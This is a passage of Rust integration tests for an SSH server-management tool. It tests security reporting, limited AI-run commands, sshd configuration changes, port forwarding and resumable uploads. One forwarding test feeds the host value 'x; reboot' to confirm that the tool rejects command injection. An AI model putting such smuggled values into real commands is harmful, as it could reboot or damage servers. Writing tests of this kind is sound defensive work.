    let me = r.accounts.iter().find(|a| a.name == user).unwrap_or_else(|| panic!("{user} in {:?}", r.accounts.iter().map(|a| &a.name).collect::<Vec<_>>()));
    assert!(me.can_login && me.keys.as_ref().is_some_and(|k| k.iter().any(|k| k.fingerprint == f.key.fingerprint)), "{me:?} vs {}", f.key.fingerprint);
    assert!(me.roles.iter().any(|x| x.contains("ess-report-test")), "{:?}", me.roles);
    assert!(r.accounts[0].name == "root");
    assert!(r.baseline.len() >= 9 && r.baseline.iter().all(|b| ["ok", "bad", "unknown", "na"].contains(&b.state.as_str())), "{:?}", r.baseline);
    assert!(r.score <= 100 && r.good + r.info + r.warn + r.bad + r.unknown > 10);
    assert!(!r.sections[0].checks.is_empty() && r.sections[0].checks.iter().all(|c| c.grade != Grade::Unknown), "sshd -T was readable as root: {:?}", r.sections[0]);

    // Without a password the user still gets what can be read, and is told what was skipped.
    let r = report(None);
    assert!(!r.privileged && r.admin == Admin::NeedPassword, "{:?}", r.admin);
    assert_eq!(grade(&r, "accounts", "sudo 설정"), Some(Grade::Unknown), "{:#?}", r.sections[2]);
    // the firewall could not be read by either: one line, the KISA one, which keeps ESS's title
    let fw = r.sections.iter().flat_map(|s| &s.checks).find(|c| c.title.starts_with("U-28 ")).unwrap();
    assert!(fw.grade == Grade::Unknown && fw.merged.iter().any(|t| t.contains("방화벽을 확인하지")), "{fw:#?}");
    assert!(r.notes.iter().any(|n| n.contains("비밀번호를 보관")), "{:?}", r.notes);
    assert!((10..=11).contains(&r.sections.len()), "the readable half is still reported");

    // A wrong password is explained, and the readable half is still reported.
    let r = report(Some("not-the-password"));
    assert!(!r.privileged && r.admin == Admin::WrongPassword, "{:?}", r.admin);
    assert!(r.notes.iter().any(|n| n.contains("맞지 않습니다")), "{:?}", r.notes);
    assert!((10..=11).contains(&r.sections.len()));

    let _ = std::fs::remove_file(&nopw);
}

#[test]
fn the_report_holds_all_67_kisa_items_of_a_real_server() {
    use ess_ssh::{Admin, Grade};
    let Some(f) = change_fixture() else { return };
    let user = f.sshd.user.clone();
    // two things the check must find: a file anyone can change under /etc, and a plain file under /dev
    let open = format!("/etc/ess-kisa-test-{user}");
    let dev = format!("/dev/ess-kisa-test-{user}");
    std::fs::write(&open, "x\n").unwrap();
    sh(&format!("chmod 666 {open}"));
    std::fs::write(&dev, "x\n").unwrap();
    // ...also when a server has more such files elsewhere than the list can show (CI runners have hundreds under /opt)
    let crowd = format!("/opt/ess-kisa-test-{user}");
    std::fs::create_dir_all(&crowd).unwrap();
    for i in 0..60 {
        std::fs::write(format!("{crowd}/{i}"), "x\n").unwrap();
    }
    sh(&format!("chmod 666 {crowd}/*"));
    let report = |pw: Option<&str>| rt().block_on(ess_ssh::security_report(&f.server, &f.key, &[], pw, Timeouts::default()));
    let with = report(Some(SUDO_PW));
    let without = report(None);
    let _ = std::fs::remove_file(&open);
    let _ = std::fs::remove_file(&dev);
    let _ = std::fs::remove_dir_all(&crowd);

    let r = with.unwrap();
    let checks: Vec<_> = r.sections.iter().flat_map(|s| &s.checks).collect();
    let get = |code: &str| *checks.iter().find(|c| c.title.starts_with(code)).unwrap();
    assert!(r.privileged && r.admin == Admin::Sudo, "{:?} {:?}", r.admin, r.notes);
    assert_eq!(r.standard.as_deref(), Some(ess_ssh::LINUX_STANDARD));
    assert_eq!(checks.iter().filter(|c| c.title.starts_with("U-")).count(), 67, "{:?}", r.notes);
    assert!(checks.len() > 67, "ESS's own checks are in the same report");
    for c in &checks {
        eprintln!("{:?} {} | {}", c.grade, c.title, c.detail);
    }
    assert!(checks.iter().all(|c| !c.detail.contains("끝까지 읽지 못했습니다")), "{checks:#?}");
    assert_eq!(get("U-25").grade, Grade::Bad, "{}", get("U-25").detail);
    assert_eq!(get("U-26").grade, Grade::Bad, "{}", get("U-26").detail);
    assert_ne!(get("U-01").grade, Grade::Unknown, "sshd -T was readable as root: {}", get("U-01").detail);
    assert_ne!(get("U-28").grade, Grade::Unknown, "{}", get("U-28").detail);

    // Without the password the rest is still read; what needs root is never called fine.
    let r = without.unwrap();
    assert!(!r.privileged, "{:?}", r.admin);
    let checks: Vec<_> = r.sections.iter().flat_map(|s| &s.checks).collect();
    assert_eq!(checks.iter().filter(|c| c.title.starts_with("U-")).count(), 67, "{:?}", r.notes);
    for code in ["U-15", "U-25", "U-59"] {
        let c = checks.iter().find(|c| c.title.starts_with(code)).unwrap();
        assert!(c.grade != Grade::Good || code == "U-59", "{code}: {}", c.detail);
    }
}

#[test]
fn ai_commands_run_on_a_real_server_with_limits_and_as_administrator_only_with_the_password() {
    let Some(f) = change_fixture() else { return };
    let go = |cmd: &str, root: bool, pw: Option<&str>, secs: u64| rt().block_on(ess_ssh::run_command(&f.server, &f.key, &[], ess_ssh::RunRequest { command: cmd, root, sudo_password: pw, limit: Duration::from_secs(secs) }, Timeouts::default())).unwrap();

    let r = go("echo hello; echo oops >&2; exit 3", false, None, 20);
    assert!(r.ran && r.code == Some(3) && r.output == "hello\noops", "stdout and stderr, and the exit code: {r:?}");
    let r = go("id -un", false, None, 20);
    assert_eq!(r.output, f.sshd.user, "runs as the login user");
    let r = go("cat", false, None, 20);
    assert!(r.ran && r.code == Some(0) && r.output.is_empty(), "standard input is closed, so a stray `cat` ends at once: {r:?}");

    // a long output keeps its beginning and its end
    let r = go("seq 1 30000", false, None, 20);
    assert!(r.truncated && r.output.starts_with("1\n2\n") && r.output.ends_with("30000") && r.output.contains("가운데 생략"), "{}", &r.output[..r.output.len().min(80)]);
    assert!(r.output.len() < 20_000, "cut to a fixed size: {}", r.output.len());
    // an endless output cannot fill memory: it is cut at the source
    let r = go("yes", false, None, 20);
    assert!(r.truncated && r.output.len() < 20_000, "{}", r.output.len());

    // time limit
    let started = std::time::Instant::now();
    let r = go("sleep 60; echo late", false, None, 6);
    assert!(r.timed_out && !r.output.contains("late") && started.elapsed() < Duration::from_secs(15), "{r:?} {:?}", started.elapsed());

    // administrator: needs the password, never prints it, and says so when it is wrong
    let r = go("id -u", true, Some(SUDO_PW), 20);
    assert!(r.ran && r.code == Some(0) && r.output == "0", "{r:?}");
    assert!(!r.output.contains(SUDO_PW));
    let r = go("id -u", true, Some("wrong"), 20);
    assert!(!r.ran && r.output.contains("맞지 않"), "{r:?}");
    let r = go("id -u", true, None, 20);
    assert!(!r.ran && r.output.contains("비밀번호"), "{r:?}");
}

#[test]
fn the_allowed_users_list_is_replaced_not_added_to_and_a_lockout_is_taken_back() {
    use ess_ssh::{ChangeOutcome, SshdPlan};
    let Some(fx) = change_fixture() else { return };
    let user = fx.server.user.clone();
    let conf = fx.paths.conf.clone();
    // The server already restricts logins in its main file (lines of a list option add up over all files).
    let orig = std::fs::read_to_string(&conf).unwrap();
    std::fs::write(&conf, format!("{orig}\nAllowUsers alice\n")).unwrap();
    let t = Timeouts::default();
    let go = |names: &str| {
        let p = SshdPlan::for_settings(&[("AllowUsers".to_string(), names.to_string())]).unwrap();
        rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), p, t)).unwrap()
    };
    let effective = || {
        let o = std::process::Command::new("sshd").args(["-T", "-f", &conf, "-C", &format!("user={user},host=localhost,addr=127.0.0.1")]).output().unwrap();
        String::from_utf8_lossy(&o.stdout).to_ascii_lowercase().lines().filter(|l| l.starts_with("allowusers ")).map(String::from).collect::<Vec<_>>()
    };
    assert_eq!(effective().len(), 2, "{:?}", effective());

    let r = go(&format!("{user}, bob"));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    assert_eq!(effective(), vec![format!("allowusers {user}"), "allowusers bob".to_string()], "alice is gone, not kept next to bob");
    let main = std::fs::read_to_string(&conf).unwrap();
    assert!(main.contains(&"# disabled by EasySecureSSH: AllowUsers alice".to_string()), "{main}");
    assert!(dropin(&fx).contains(&format!("AllowUsers {user} bob")), "{}", dropin(&fx));
    assert!(std::fs::read_dir(format!("{}/lists", fx.paths.backup_dir)).unwrap().count() >= 2, "the file it changed is kept");

    // An empty list removes the restriction.
    let r = go("");
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    assert!(effective().is_empty(), "{:?}", effective());
    assert!(!dropin(&fx).to_lowercase().contains("allowusers"), "{}", dropin(&fx));

    // A list without the account being used locks the new login out: everything is put back.
    std::fs::write(&conf, format!("{orig}\nAllowUsers alice\n")).unwrap();
    let r = go("bob");
    assert_eq!(r.outcome, ChangeOutcome::RolledBack, "{r:?}");
    settle(&fx);
    let main = std::fs::read_to_string(&conf).unwrap();
    assert!(main.contains(&"\nAllowUsers alice".to_string()) && !main.contains("disabled by EasySecureSSH"), "{main}");
    assert_eq!(effective().len(), 2, "{:?}", effective());
}

#[test]
fn a_free_form_match_block_stays_last_works_for_that_user_only_and_a_bad_one_is_refused() {
    use ess_ssh::{ChangeOutcome, SshdPlan};
    let Some(fx) = change_fixture() else { return };
    let conf = fx.paths.conf.clone();
    let t = Timeouts::default();
    let go = |pairs: &[(&str, &str)]| {
        let pairs: Vec<(String, String)> = pairs.iter().map(|(a, b)| (a.to_string(), b.to_string())).collect();
        let p = SshdPlan::for_settings(&pairs).unwrap();
        rt().block_on(ess_ssh::sshd_change_with(&fx.paths, &fx.server, &fx.key, None, &[], Some(SUDO_PW), p, t)).unwrap()
    };
    let tries = |who: &str| {
        let o = std::process::Command::new("sshd").args(["-T", "-f", &conf, "-C", &format!("user={who},host=localhost,addr=127.0.0.1")]).output().unwrap();
        String::from_utf8_lossy(&o.stdout).to_ascii_lowercase().lines().find(|l| l.starts_with("maxauthtries ")).unwrap_or("").to_string()
    };

    let r = go(&[("MaxAuthTries", "3")]);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    let r = go(&[("@advanced", "Match User sshtest\n    MaxAuthTries 2")]);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    assert_eq!(tries("sshtest"), "maxauthtries 2");
    assert_eq!(tries("someone"), "maxauthtries 3", "the Match block does not leak to others");

    // A later ordinary change lands before the block, so the block does not swallow it.
    let r = go(&[("MaxAuthTries", "4")]);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    assert_eq!(tries("someone"), "maxauthtries 4", "{}", dropin(&fx));
    assert_eq!(tries("sshtest"), "maxauthtries 2");
    let d = dropin(&fx);
    assert!(d.find("MaxAuthTries 4").unwrap() < d.find("# ESS-ADVANCED-BEGIN").unwrap(), "{d}");
    assert!(d.trim_end().ends_with("# ESS-ADVANCED-END"), "{d}");

    // The login being used still works with an unrelated Match in place, and the main file's own
    // lines (after the Include) are not swallowed by it.
    let main = std::fs::read_to_string(&conf).unwrap();
    assert!(main.lines().any(|l| l.trim_start().starts_with("PasswordAuthentication")), "{main}");

    // Nonsense is refused by sshd and nothing changes.
    let before = dropin(&fx);
    let r = go(&[("@advanced", "Match Nonsense x\n    NoSuchOption 1")]);
    assert_ne!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    assert_eq!(dropin(&fx), before);

    // Emptying the box removes the block.
    let r = go(&[("@advanced", "")]);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    settle(&fx);
    assert_eq!(tries("sshtest"), "maxauthtries 4");
    assert!(!dropin(&fx).contains("ESS-ADVANCED"), "{}", dropin(&fx));
}

// ---- local port forwarding (ssh -L) -----------------------------------------------------------

/// A throw-away TCP echo server on 127.0.0.1 (stands in for "a database on the server").
fn echo_server() -> u16 {
    use std::io::{Read, Write};
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for conn in l.incoming().flatten() {
            std::thread::spawn(move || {
                let mut c = conn;
                let mut buf = [0u8; 4096];
                while let Ok(n) = c.read(&mut buf) {
                    if n == 0 || c.write_all(&buf[..n]).is_err() {
                        break;
                    }
                }
            });
        }
    });
    port
}

/// The forward tests hand out and re-use port numbers ("free port", then bind it later). Two of them
/// running at once could be given the same number, so they run one after the other.
fn fwd_guard() -> std::sync::MutexGuard<'static, ()> {
    static LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
    LOCK.lock().unwrap_or_else(|e| e.into_inner())
}

fn free_port() -> u16 {
    TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port()
}

fn fwd(local: u16, dest_host: &str, dest_port: u16) -> ess_core::Forward {
    ess_core::Forward { id: "f1".into(), name: "test".into(), local_port: local, dest_host: dest_host.into(), dest_port }
}

fn start_fwd(
    rt: &tokio::runtime::Runtime,
    data: &VaultData,
    sid: &str,
    f: &ess_core::Forward,
) -> Result<ess_ssh::ForwardHandle, Error> {
    let server = data.server(sid).unwrap().clone();
    let key = data.key(&server.key_id).unwrap().clone();
    let via = data.route_for(sid).unwrap();
    rt.block_on(start_forward(&server, &key, &via, f, Timeouts::default()))
}

/// Send `msg` through `127.0.0.1:port` and read the same bytes back.
fn echo_round_trip(port: u16, msg: &[u8]) -> std::io::Result<Vec<u8>> {
    use std::io::{Read, Write};
    let mut c = std::net::TcpStream::connect(("127.0.0.1", port))?;
    c.set_read_timeout(Some(Duration::from_secs(10)))?;
    c.write_all(msg)?;
    let mut got = vec![0u8; msg.len()];
    c.read_exact(&mut got)?;
    Ok(got)
}

#[test]
fn forward_carries_traffic_both_ways_and_stops_cleanly() {
    let _g = fwd_guard();
    let Some((_sshd, data, sid)) = fixture(None) else { return };
    let rt = rt();
    let echo = echo_server();
    let local = free_port();
    let h = start_fwd(&rt, &data, &sid, &fwd(local, "127.0.0.1", echo)).unwrap();
    assert_eq!(h.local_port(), local);
    assert_eq!(h.info().phase, ForwardPhase::Running);

    assert_eq!(echo_round_trip(local, b"hello through ssh").unwrap(), b"hello through ssh");
    // Several connections at once, and a big payload (larger than one SSH packet / window).
    let big: Vec<u8> = (0..300_000u32).map(|i| (i % 251) as u8).collect();
    let threads: Vec<_> = (0..4)
        .map(|_| {
            let big = big.clone();
            std::thread::spawn(move || {
                use std::io::{Read, Write};
                let mut c = std::net::TcpStream::connect(("127.0.0.1", local)).unwrap();
                c.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
                let mut w = c.try_clone().unwrap();
                let data = big.clone();
                let writer = std::thread::spawn(move || w.write_all(&data).unwrap());
                let mut got = vec![0u8; big.len()];
                c.read_exact(&mut got).unwrap();
                writer.join().unwrap();
                assert!(got == big, "payload came back changed");
            })
        })
        .collect();
    for t in threads {
        t.join().unwrap();
    }
    let info = h.info();
    assert!(info.total >= 5, "{info:?}");
    assert!(info.last_error.is_none(), "{info:?}");

    // Off: the port is closed again as soon as stop() returns.
    rt.block_on(h.stop());
    let e = std::net::TcpStream::connect(("127.0.0.1", local)).unwrap_err();
    assert_eq!(e.kind(), std::io::ErrorKind::ConnectionRefused, "{e}");
    // ...and it can be switched on again on the same port.
    let h = start_fwd(&rt, &data, &sid, &fwd(local, "127.0.0.1", echo)).unwrap();
    assert_eq!(echo_round_trip(local, b"again").unwrap(), b"again");
    rt.block_on(h.stop());
}

#[test]
fn forward_refuses_a_local_port_that_is_taken() {
    let _g = fwd_guard();
    let Some((_sshd, data, sid)) = fixture(None) else { return };
    let rt = rt();
    let echo = echo_server();
    let busy = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = busy.local_addr().unwrap().port();
    let err = start_fwd(&rt, &data, &sid, &fwd(port, "127.0.0.1", echo)).err().expect("must fail").to_string();
    assert!(err.contains(&format!("{port}번 포트")) && err.contains("이미 다른 프로그램"), "{err}");
    drop(busy);

    // Two forwards cannot share a port either, and the first one keeps working.
    let a = start_fwd(&rt, &data, &sid, &fwd(port, "127.0.0.1", echo)).unwrap();
    let err = start_fwd(&rt, &data, &sid, &fwd(port, "127.0.0.1", echo)).err().expect("must fail").to_string();
    assert!(err.contains("이미 다른 프로그램"), "{err}");
    assert_eq!(echo_round_trip(port, b"x").unwrap(), b"x", "the first one still works");
    rt.block_on(a.stop());
}

#[test]
fn forward_says_so_when_the_server_cannot_reach_the_destination() {
    let _g = fwd_guard();
    let Some((_sshd, data, sid)) = fixture(None) else { return };
    let rt = rt();
    let nothing_listens = free_port();
    let local = free_port();
    let err = start_fwd(&rt, &data, &sid, &fwd(local, "127.0.0.1", nothing_listens)).err().expect("must fail").to_string();
    assert!(err.contains(&format!("127.0.0.1:{nothing_listens}")) && err.contains("거부"), "{err}");
    // A name that does not exist is a failure, not a hang.
    let err = start_fwd(&rt, &data, &sid, &fwd(local, "no-such-host.invalid", 80)).err().expect("must fail").to_string();
    assert!(err.contains("no-such-host.invalid:80"), "{err}");
    // Nothing is left listening after a failed start.
    assert!(std::net::TcpStream::connect(("127.0.0.1", local)).is_err());
}

#[test]
fn forward_reports_a_destination_that_goes_away_later_without_stopping() {
    let _g = fwd_guard();
    use std::io::Read;
    let Some((_sshd, data, sid)) = fixture(None) else { return };
    let rt = rt();
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let dest = l.local_addr().unwrap().port();
    let local = free_port();
    let h = start_fwd(&rt, &data, &sid, &fwd(local, "127.0.0.1", dest)).unwrap();
    drop(l); // the destination program quits after the forward was switched on
    // The local program just sees its connection end.
    let mut c = std::net::TcpStream::connect(("127.0.0.1", local)).unwrap();
    c.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let mut b = [0u8; 8];
    assert!(matches!(c.read(&mut b), Ok(0) | Err(_)));
    let mut info = h.info();
    for _ in 0..50 {
        if info.last_error.is_some() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
        info = h.info();
    }
    assert_eq!(info.phase, ForwardPhase::Running, "one refused connection does not end the forward");
    assert!(info.last_error.as_deref().is_some_and(|m| m.contains("거부")), "{info:?}");
    rt.block_on(h.stop());
}

#[test]
fn forward_explains_a_server_that_forbids_forwarding_and_bad_logins() {
    let _g = fwd_guard();
    let rt = rt();
    let echo = echo_server();
    // sshd with AllowTcpForwarding no.
    if let Some((_sshd, data, sid)) = fixture_conf(None, "AllowTcpForwarding no") {
        let err = start_fwd(&rt, &data, &sid, &fwd(free_port(), "127.0.0.1", echo)).err().expect("must fail").to_string();
        assert!(err.contains("AllowTcpForwarding"), "{err}");
    }

    let Some((_sshd, mut data, sid)) = fixture(None) else { return };
    // A key the server does not know.
    let good = data.keys[0].clone();
    data.keys[0] = generate_key("stranger", 1_700_000_000).unwrap();
    data.keys[0].id = good.id.clone();
    let err = start_fwd(&rt, &data, &sid, &fwd(free_port(), "127.0.0.1", echo)).err().expect("must fail").to_string();
    assert!(err.contains("로그인이 거부되었습니다"), "{err}");
    data.keys[0] = good;
    // A host key that was never confirmed / one that changed.
    let pinned = data.server(&sid).unwrap().host_key_fingerprint.clone();
    data.server_mut(&sid).unwrap().host_key_fingerprint = None;
    let err = start_fwd(&rt, &data, &sid, &fwd(free_port(), "127.0.0.1", echo)).err().expect("must fail").to_string();
    assert!(err.contains("아직 확인하지 않았습니다"), "{err}");
    data.server_mut(&sid).unwrap().host_key_fingerprint = Some("SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA".into());
    let err = start_fwd(&rt, &data, &sid, &fwd(free_port(), "127.0.0.1", echo)).err().expect("must fail").to_string();
    assert!(err.contains("호스트 키가 처음 확인한 것과 다릅니다"), "{err}");
    data.server_mut(&sid).unwrap().host_key_fingerprint = pinned;
    // Bad input never reaches the network.
    let err = start_fwd(&rt, &data, &sid, &fwd(free_port(), "x; reboot", 1)).err().expect("must fail").to_string();
    assert!(err.contains("목적지 주소"), "{err}");
}

#[test]
fn forward_ends_with_a_reason_when_the_connection_breaks() {
    let _g = fwd_guard();
    let Some((sshd, data, sid)) = fixture(None) else { return };
    let rt = rt();
    let echo = echo_server();
    let local = free_port();
    let h = start_fwd(&rt, &data, &sid, &fwd(local, "127.0.0.1", echo)).unwrap();
    assert_eq!(echo_round_trip(local, b"up").unwrap(), b"up");
    // Kill the server-side processes of this user: the SSH connection of the forward dies.
    let _ = Command::new("pkill").args(["-KILL", "-u", &sshd.user]).output();
    let mut info = h.info();
    for _ in 0..150 {
        if info.phase == ForwardPhase::Dropped {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
        info = h.info();
    }
    assert_eq!(info.phase, ForwardPhase::Dropped, "{info:?}");
    assert!(info.detail.contains("연결이 끊어졌습니다"), "{info:?}");
    // Nothing listens any more, and stopping a dropped forward is fine.
    assert!(std::net::TcpStream::connect(("127.0.0.1", local)).is_err());
    rt.block_on(h.stop());
}

#[test]
fn forward_works_through_a_jump_host() {
    let _g = fwd_guard();
    let Some(j) = jump(|_| None, "") else { return };
    let rt = rt();
    let echo = echo_server();
    let local = free_port();
    // The destination is "as seen from the target server" - the echo server runs on this machine, i.e. on the target.
    let h = start_fwd(&rt, &j.data, &j.tid, &fwd(local, "127.0.0.1", echo)).unwrap();
    assert_eq!(echo_round_trip(local, b"via bastion").unwrap(), b"via bastion");
    rt.block_on(h.stop());
    assert!(std::net::TcpStream::connect(("127.0.0.1", local)).is_err());
    // A bastion that forbids tunnels is named in the message.
    let Some(j) = jump(|_| None, "AllowTcpForwarding no") else { return };
    let err = start_fwd(&rt, &j.data, &j.tid, &fwd(free_port(), "127.0.0.1", echo)).err().expect("must fail").to_string();
    assert!(err.contains("경유 서버 'bastion'"), "{err}");
}

#[test]
fn forward_dropping_the_handle_switches_it_off() {
    let _g = fwd_guard();
    let Some((_sshd, data, sid)) = fixture(None) else { return };
    let rt = rt();
    let echo = echo_server();
    let local = free_port();
    let h = start_fwd(&rt, &data, &sid, &fwd(local, "127.0.0.1", echo)).unwrap();
    drop(h);
    let mut closed = false;
    for _ in 0..50 {
        if std::net::TcpStream::connect(("127.0.0.1", local)).is_err() {
            closed = true;
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(closed, "the port must close once the handle is gone");
}

// ---- resuming interrupted transfers ----------------------------------------------------------

use sha2::{Digest, Sha256};

fn sha(path: impl AsRef<Path>) -> String {
    format!("{:x}", Sha256::digest(std::fs::read(path).unwrap()))
}

/// `size` bytes that do not repeat (so a wrong offset cannot go unnoticed).
fn random_file(path: &Path, size: usize) {
    sh(&format!("head -c {size} /dev/urandom > '{}'", path.display()));
}

/// Cut every connection of the login user: what a dropped network looks like to the client.
fn drop_connections(u: &Up) {
    let _ = Command::new("pkill").args(["-KILL", "-u", &u.sshd.user]).output();
}

fn file_len(p: impl AsRef<Path>) -> u64 {
    std::fs::metadata(p).unwrap().len()
}

/// Upload `f` to `~`, calling `cb` with every progress report.
fn up_with(u: &Up, f: &Path, policy: Overwrite, cancel: &AtomicBool, cb: &mut (dyn FnMut(&Progress) + Send)) -> UploadReport {
    let plan = plan_local(&[f.to_path_buf()]).unwrap();
    rt().block_on(upload(&u.server, &u.key, &[], &req(&plan, "~", policy), cancel, cb)).unwrap()
}

fn down_with(u: &Up, names: &[&str], local: &Path, policy: Overwrite, cancel: &AtomicBool, cb: &mut (dyn FnMut(&Progress) + Send)) -> DownloadReport {
    let names: Vec<String> = names.iter().map(|n| n.to_string()).collect();
    let dir = u.sshd.home.clone();
    rt().block_on(download(&u.server, &u.key, &[], &DownloadRequest { dir: &dir, names: &names, local_dir: local, policy, timeouts: Timeouts::default() }, cancel, cb)).unwrap()
}

const SIZE: usize = 48_000_000;

/// Start an upload and stop it once `at` bytes went through: by cancelling it, or by cutting the connection.
fn interrupted_upload(u: &Up, f: &Path, at: u64, drop_net: bool) -> UploadReport {
    let cancel = AtomicBool::new(false);
    let mut stopped = false;
    up_with(u, f, Overwrite::Skip, &cancel, &mut |p| {
        if p.bytes_done >= at && !stopped {
            stopped = true;
            if drop_net { drop_connections(u) } else { cancel.store(true, Ordering::Relaxed) }
        }
    })
}

#[test]
fn an_upload_that_lost_its_connection_continues_and_the_result_is_identical() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("big.bin");
    random_file(&f, SIZE);

    let r = interrupted_upload(&u, &f, 12_000_000, true);
    assert!(!r.cancelled && r.uploaded == 0 && !r.failed.is_empty(), "the connection broke: {r:?}");
    assert_eq!(r.kept_partial, ["big.bin"]);
    assert!(!home(&u).join("big.bin").exists(), "never under the real name");
    let part = home(&u).join(".big.bin.ess-part");
    let had = file_len(&part);
    assert!(had > 0 && (had as usize) < SIZE, "partly there: {had}");
    assert!(home(&u).join(".big.bin.ess-part.json").exists());

    let mut seen: Vec<Progress> = vec![];
    let r = up_with(&u, &f, Overwrite::Skip, &AtomicBool::new(false), &mut |p| seen.push(p.clone()));
    assert_eq!((r.uploaded, r.resumed, r.failed.len(), r.cancelled), (1, 1, 0, false), "{r:?}");
    assert!(r.notes.is_empty() && r.kept_partial.is_empty(), "{r:?}");
    assert_eq!(sha(home(&u).join("big.bin")), sha(&f), "same bytes in the end");
    assert!(leftover_parts(&home(&u)).is_empty(), "temporary file and sidecar are gone");
    // the progress says where it continued, counts that part as done and never goes backwards
    assert_eq!(seen.iter().find_map(|p| p.resume_from), Some(had));
    let last = seen.last().unwrap();
    assert_eq!((last.bytes_done, last.bytes_total, last.resumed), (SIZE as u64, SIZE as u64, had));
    assert!(seen.windows(2).all(|w| w[0].bytes_done <= w[1].bytes_done));
    // only the rest crossed the network: nothing is reported below the point it continued from
    assert!(seen.iter().filter(|p| p.bytes_done < had).count() <= 1);
}

#[test]
fn a_cancelled_upload_continues_too_and_can_be_cancelled_again() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("data.bin");
    random_file(&f, 30_000_000);

    let r = interrupted_upload(&u, &f, 5_000_000, false);
    assert!(r.cancelled);
    let first = file_len(home(&u).join(".data.bin.ess-part"));
    assert!(first > 0);
    // cancel the continuation as well: the temporary file grows
    let cancel = AtomicBool::new(false);
    let mut start = None;
    let r = up_with(&u, &f, Overwrite::Skip, &cancel, &mut |p| {
        start = start.or(p.resume_from);
        if p.bytes_done >= first + 6_000_000 { cancel.store(true, Ordering::Relaxed); }
    });
    assert!(r.cancelled && r.notes.is_empty(), "{r:?}");
    assert_eq!(start, Some(first));
    let second = file_len(home(&u).join(".data.bin.ess-part"));
    assert!(second > first, "{first} -> {second}");

    let r = up_with(&u, &f, Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.resumed), (1, 1), "{r:?}");
    assert_eq!(sha(home(&u).join("data.bin")), sha(&f));
    assert!(leftover_parts(&home(&u)).is_empty());
}

#[test]
fn an_upload_starts_over_when_the_local_file_changed() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("doc.bin");
    random_file(&f, 20_000_000);

    // (1) a different size
    assert!(interrupted_upload(&u, &f, 4_000_000, false).cancelled);
    random_file(&f, 20_000_123);
    let mut seen_from = vec![];
    let r = up_with(&u, &f, Overwrite::Skip, &AtomicBool::new(false), &mut |p| seen_from.push(p.resume_from));
    assert_eq!((r.uploaded, r.resumed), (1, 0), "{r:?}");
    assert_eq!(r.notes.len(), 1, "{r:?}");
    assert!(r.notes[0].contains("달라져서 처음부터"), "{:?}", r.notes);
    assert!(seen_from.iter().all(|x| x.is_none()), "nothing was continued");
    assert_eq!(sha(home(&u).join("doc.bin")), sha(&f));
    assert!(leftover_parts(&home(&u)).is_empty());

    // (2) same size and same content, only the modification time differs
    let g = tmp.path().join("same.bin");
    random_file(&g, 20_000_000);
    assert!(interrupted_upload(&u, &g, 4_000_000, false).cancelled);
    let later = std::time::SystemTime::now() + Duration::from_secs(3600);
    std::fs::File::options().write(true).open(&g).unwrap().set_modified(later).unwrap();
    let r = up_with(&u, &g, Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert_eq!(sha(home(&u).join("same.bin")), sha(&g));
}

#[test]
fn an_upload_starts_over_when_the_end_of_the_part_on_the_server_differs() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("t.bin");
    random_file(&f, 20_000_000);
    assert!(interrupted_upload(&u, &f, 6_000_000, false).cancelled);
    let part = home(&u).join(".t.bin.ess-part");
    let len = file_len(&part);
    assert!(len > 70_000);
    // damage one byte inside the last 64 KiB (as root, bypassing the login user); the file is random, so the byte
    // written is one that is not already there
    let other = if std::fs::read(&f).unwrap()[(len - 100) as usize] == b'Z' { 'Y' } else { 'Z' };
    sh(&format!("printf '{other}' | dd of='{}' bs=1 seek={} conv=notrunc 2>/dev/null", part.display(), len - 100));

    let r = up_with(&u, &f, Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert!(r.notes[0].contains("끝이 원본과 달라서"), "{:?}", r.notes);
    assert_eq!(sha(home(&u).join("t.bin")), sha(&f), "the damaged part was not reused");
}

#[test]
fn an_upload_ignores_a_part_that_belongs_to_something_else_or_has_no_sidecar() {
    let Some(u) = up_fixture() else { return };
    let tmp = tempfile::tempdir().unwrap();
    let f = tmp.path().join("w.bin");
    random_file(&f, 3_000_000);
    // junk that looks like a temporary file, without a sidecar
    std::fs::write(home(&u).join(".w.bin.ess-part"), vec![9u8; 100_000]).unwrap();
    sh(&format!("chown {u}: {h}/.w.bin.ess-part", u = u.sshd.user, h = u.sshd.home));
    let r = up_with(&u, &f, Overwrite::Skip, &AtomicBool::new(false), &mut |_| {});
    assert_eq!((r.uploaded, r.resumed, r.notes.len()), (1, 0, 1), "{r:?}");
    assert_eq!(sha(home(&u).join("w.bin")), sha(&f));
